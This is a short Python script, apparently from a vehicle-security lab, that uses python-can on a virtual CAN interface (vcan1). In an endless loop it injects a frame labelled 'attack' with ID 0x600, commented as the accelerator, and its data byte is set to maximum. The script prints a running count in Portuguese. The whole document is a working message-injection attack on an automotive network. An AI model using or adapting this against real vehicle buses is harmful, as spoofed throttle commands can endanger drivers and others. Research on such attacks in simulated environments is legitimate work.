import can

bus = can.interface.Bus(channel='vcan1', interface='socketcan')
contador = 0

while True:
    msg = bus.recv(timeout=0.001)
    attack = can.Message(arbitration_id=0x600, #acelerador
                             data=[0xFF, 0x00, 0x00, 0x00],
                             is_extended_id=False)
        
    bus.send(attack)
    contador += 1
    print(f"\rMensagens enviadas: {contador} vezes", end="", flush=True)
